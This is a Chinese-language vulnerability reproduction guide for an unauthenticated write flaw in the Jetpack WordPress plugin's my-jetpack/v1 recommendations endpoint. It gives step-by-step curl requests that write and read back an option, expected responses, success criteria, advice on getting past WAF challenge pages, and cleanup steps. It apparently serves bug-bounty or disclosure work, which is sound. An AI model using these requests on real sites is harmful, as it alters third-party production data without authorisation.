# Jetpack my-jetpack/v1 recommendations/evaluation/result —— 匿名写 option 并回读

## 0. 漏洞本体

WordPress 插件 Jetpack 注册的 REST 命名空间 `my-jetpack/v1`，回调：

```
POST /wp-json/my-jetpack/v1/site/recommendations/evaluation/result
```

该回调**未声明 permission_callback**（或声明为 __return_true），WP_REST_Server 对匿名请求直接放行。
请求体 `{"recommendations": {<module_slug>: <score>, ...}}` 被写入 Jetpack 选项
`recommendations_evaluation`，并且回调在同一响应里把刚写入的字典按分数排序后以 JSON 数组回显
（`get_recommended_modules()`）。因此**写入 + 读回可在同一条请求内自证**，无需二次查询。

同命名空间的 `site/products/install|activate|deactivate` 权限门完好（401 rest_forbidden），
说明缺口只在这一个 `result` 回调，不是整站鉴权兜底缺失。

影响边界：写入目标是 Jetpack 推荐模块评分字典，只能污染 wp-admin 侧 My Jetpack 推荐位与
module 排序；不含订单/交付/凭据读取，未取得命令执行或文件写 → medium。

## 1. 前置条件

- 目标为 WordPress 且安装并激活 Jetpack（`my-jetpack/v1` 命名空间存在）
- 零账号、零 Cookie、零 Authorization、零 nonce
- 必须直连：`curl --noproxy '*'`。经平台 mitm 代理会被 Cloudflare 挑战页污染
  （响应含 `<title>Just a moment...</title>` 时结论全部作废，换出口或直连重来）
- UA 用桌面浏览器串；串行 ≥1s

## 2. 完整复现

```bash
T=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(curl -sk -m 20 --noproxy '*' -A "$UA")

# 2.1 指纹：命名空间已注册
"${C[@]}" "$T/wp-json/my-jetpack/v1" | head -c 400; echo

# 2.2 方法基线：同路径 GET 应为 404 rest_no_route（只注册了 POST）
"${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/wp-json/my-jetpack/v1/site/recommendations/evaluation/result"
# 期望：404 114
# {"code":"rest_no_route","message":"No route was found matching the URL and request method."}

# 2.3 匿名写入（核心）
"${C[@]}" -X POST -H 'Content-Type: application/json' \
  -d '{"recommendations":{"zz_probe_9f2a":1}}' \
  "$T/wp-json/my-jetpack/v1/site/recommendations/evaluation/result"
# 期望：200 17
# ["zz_probe_9f2a"]

# 2.4 覆盖验证：证明是可持久化 option，不是一次性缓存
"${C[@]}" -X POST -H 'Content-Type: application/json' \
  -d '{"recommendations":{"zz_probe_9f2a":1,"zz_second_7c41":2}}' \
  "$T/wp-json/my-jetpack/v1/site/recommendations/evaluation/result"
# 期望：200 34
# ["zz_second_7c41","zz_probe_9f2a"]     ← 按分数降序，且随上一发变化

# 2.5 清理（空数组 → get_recommended_modules() 回落 null）
"${C[@]}" -X POST -H 'Content-Type: application/json' \
  -d '{"recommendations":[]}' \
  "$T/wp-json/my-jetpack/v1/site/recommendations/evaluation/result"
# 期望：200 0

# 2.6 对照：同命名空间其余写路由权限门在位
"${C[@]}" -X POST -H 'Content-Type: application/json' -d '{"products":[]}' \
  "$T/wp-json/my-jetpack/v1/site/products/install" -o /dev/null -w '%{http_code}\n'
# 期望：401  {"code":"rest_forbidden",...,"data":{"status":401}}
```

## 3. 判据

三条同时成立才算命中：

1. 匿名 POST 返回 **200** 且响应体等于刚提交的键构成的数组；
2. 第二次提交（换/加键）后回显**随之变化**（option 已落库并被本路由读回）；
3. 同路径 **GET → 404 rest_no_route**（证明只注册了 POST，200 不是软 404 / SPA 兜底 / 缓存页）。

**证伪条件**：若 2.3 / 2.4 返回 401/403 而无回显，或第二次回显不随第一次变化 ⇒ 结论不成立。

## 4. 判读陷阱（本类端点通用）

- `400 rest_invalid_param` **不能**当阴性依据。WP core `WP_REST_Server::dispatch()` 中
  `has_valid_params()` / `sanitize_params()` 在 `respond_to_request()`（内部才调
  permission_callback）之前执行。带一个不存在的产品名/非法字段时先被 schema 拦成 400，
  属"未到达权限回调"。必须带 **schema-valid 空体**（如 `{"products":[]}`）才能拿到真正的
  401/403 对照。
- 404 `rest_no_route` 不是"端点不存在"，而是"该路径存在但此方法未注册"——恰恰是 POST 命中的前提证据。
- 同名不同命名空间：同一站点的 `jetpack/v1`（options 写路由）实测全 401/403，**不能**据此否定
  `my-jetpack/v1` 的这一条。枚举时应把 `/wp-json/` 根索引里所有含 `jetpack` 的命名空间逐个取路由表。
- WAF/边缘层污染：响应体出现 `<title>Just a moment...</title>` 或 CSP `default-src 'none'`
  即挑战页，必须 `--noproxy '*'` 复核，否则会把挑战页误判成 401/403 业务拒绝。

## 5. 无副作用约定

只写自造标记键（`zz_probe_<rand>` / `zz_second_<rand>`，值是随意分数），验完立刻
`{"recommendations":[]}` 清空；不要写入真实 module slug（会实际改变生产站 My Jetpack 推荐位排序），
不要尝试通过污染推荐位诱导管理员安装插件（那是另一条链，未验证且副作用不可控）。